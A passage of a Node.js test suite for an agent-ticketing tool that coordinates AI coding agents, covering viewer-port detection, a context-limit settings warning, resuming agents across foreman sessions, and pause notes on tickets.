    h = await ss(other.address().port);
    assert.match(h.ctx, /^Viewer: port \d+ answers as something else, so none was started/m);
    other.close();
    // a viewer whose root does not reach this board is not reused
    const elsewhere = http.createServer((q, s) => { s.setHeader('content-type', 'application/json'); s.end(JSON.stringify({ viewer: 'agent-tickets', pid: 1, root: '/nonexistent-root', depth: 1 })); }).listen(0, '127.0.0.1');
    await new Promise((res) => elsewhere.once('listening', res));
    h = await ss(elsewhere.address().port);
    assert.match(h.ctx, /^Viewer: the one on http:\/\/127\.0\.0\.1:\d+\/ shows the boards under \/nonexistent-root, not this one/m);
    elsewhere.close();
    // a port that does not answer in time
    const mute = http.createServer(() => {}).listen(0, '127.0.0.1');
    await new Promise((res) => mute.once('listening', res));
    h = await ss(mute.address().port);
    assert.match(h.ctx, /^Viewer: port \d+ did not answer in time/m);
    mute.closeAllConnections?.();
    mute.close();
    // off: nothing is said about a viewer
    const o = await shAsync(r.dir, ['session-start'], { input: JSON.stringify({ cwd: r.dir }), env: { AGT_VIEWER_PORT: 'off' } });
    assert.doesNotMatch(o.out, /Viewer:/);
  } finally {
    if (pid) try { process.kill(pid); } catch {}
  }
});

test('SYD7AK: a foreman_context_soft below 80000 gets a NOTE, and is kept', () => {
  const r = repo({ foreman_context_soft: 50000 });
  r.k('agent', todo(r), 'worker', 'wsoft');
  const o = r.k('next').out;
  assert.match(o, /^NOTE settings\.json: foreman_context_soft is 50000, below 80000\. A fresh session after \/clear already measures about 56k tokens, so a lower soft limit makes the foreman hand off again and again until the circuit breaker stops it\. The value is kept; 80000 or more is advised\.$/m);
  assert.doesNotMatch(repo().k('next').out, /foreman_context_soft is/);
});

test('2PQ7ZB: an agent recorded under another foreman session is new, not resume; same session and records without a session are unchanged', () => {
  const r = repo();
  const id = todo(r, 'Satu');
  const rec = (ticket, role, agent, session) => assert.equal(r.k('agent', ticket, role, agent, ...(session ? ['--session', session] : [])).code, 0);
  const next = (session) => r.k('next', { env: session ? { CLAUDE_CODE_SESSION_ID: session } : {} }).out;
  // the agent asked the owner and was answered: it is its turn again (DOD line)
  const again = (ticket, agent) => {
    assert.equal(r.k('question', 'new', 'Warna?', '--ticket', ticket, { role: 'worker', agent }).code, 0);
    assert.equal(r.k('answer', ticket, 'Q1', 'biru').code, 0);
  };
  rec(id, 'worker', 'wsess1', 'S1');
  again(id, 'wsess1');
  assert.match(next('S1'), new RegExp(`^DOD ${id} resume wsess1`, 'm')); // same session
  assert.match(next('S2'), new RegExp(`^DOD ${id} new \\(previous worker wsess1 is from an earlier foreman session and cannot be resumed; record the new one with --retire\\) model=sonnet`, 'm'));
  assert.match(next(), new RegExp(`^DOD ${id} resume wsess1`, 'm')); // current session unknown: as before
  assert.match(r.k('workers', { env: { CLAUDE_CODE_SESSION_ID: 'S2' } }).out, /WORKER wsess1 from an earlier foreman session \(cannot be resumed\)/);
  // a record with no session id (an older board) is resumed as before
  const id2 = todo(r, 'Dua');
  rec(id2, 'worker', 'wold');
  again(id2, 'wold');
  assert.match(next('S2'), new RegExp(`^DOD ${id2} resume wold`, 'm'));
  // a foreign worker is not offered for a related ticket either
  const id3 = todo(r, 'Tiga', ['--related', id]);
  const o = next('S2');
  assert.doesNotMatch(o.split('\n').find((l) => l.startsWith(`DOD ${id3}`)) || '', /reuse wsess1|idle: wsess1/);
  // a reviewer of an earlier session
  const t = todo(r, 'Rev');
  rec(t, 'worker', 'wrev', 'S1');
  rec(t, 'reviewer', 'rvsess1', 'S1');
  assert.equal(r.k('propose', t, '--done-when', '- [ ] x ada', '--out-of-scope', 'y', { role: 'worker', agent: 'wrev' }).code, 0);
  assert.match(next('S1'), new RegExp(`^REVIEW ${t} dod resume rvsess1`, 'm'));
  assert.match(next('S2'), new RegExp(`^REVIEW ${t} dod new \\(previous reviewer rvsess1 is from an earlier foreman session and cannot be resumed; record the new one with --retire\\) model=opus`, 'm'));
  // and the new reviewer is recorded the way the existing flow does
  assert.equal(r.k('agent', t, 'reviewer', 'rvnew', '--session', 'S2', '--retire').code, 0);
  assert.match(next('S2'), new RegExp(`^WAIT ${t} reviewer rvnew`, 'm'));
});

test('AGT-56 pause note: the next worker reads it first; a replacement is told of the work; handing over clears it', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  const file = () => {
    const dir = path.join(r.dir, '.agent-tickets');
    const hit = fs.readdirSync(dir, { recursive: true }).find((f) => String(f).includes(id) && String(f).endsWith('.md'));
    return fs.readFileSync(path.join(dir, String(hit)), 'utf8');
  };
  assert.doesNotMatch(file(), /## Pause note/, 'no empty section on a ticket');
  r.k('pause', '--words', 'berhenti dulu');
  const o = r.k('write', id, 'Pause note', 'Selesai: butir 1. Berikutnya: butir 2.', W);
  assert.equal(o.code, 0, o.out);
  r.k('resume', '--words', 'lanjut');
  const b = r.k('brief', id, '--role', 'worker').out;
  assert.match(b, /PAUSE NOTE[^\n]*\nSelesai: butir 1/);
  assert.equal(b.match(/Selesai: butir 1/g).length, 1, 'printed once');
});

test('AGT-56 pause note in work: a worktree with work is pointed out; submit removes the note', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const brief = () => r.k('brief', id, '--role', 'worker').out;
  assert.doesNotMatch(brief(), /already holds work|PAUSE NOTE/, 'a fresh worktree');
  fs.writeFileSync(path.join(wt, 'app.txt'), 'one\ntwo\nthree\n');
  fs.writeFileSync(path.join(wt, 'baru.txt'), 'x\n');
  assert.match(brief(), /already holds work/, 'uncommitted changes');
  fs.rmSync(path.join(wt, 'baru.txt'));
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
  assert.match(brief(), /already holds work/, 'commits');
  r.k('write', id, 'Pause note', 'Berikutnya: submit.', W);
  assert.match(brief(), /PAUSE NOTE/);
  r.k('write', id, 'Handoff', 'Baris empat.', W);
  const o = r.k('submit', id, '--tests', 'node --test t.test.mjs', W);
  assert.equal(o.code, 0, o.out);
  assert.doesNotMatch(r.k('show', id).out, /Pause note|Berikutnya: submit/);
});
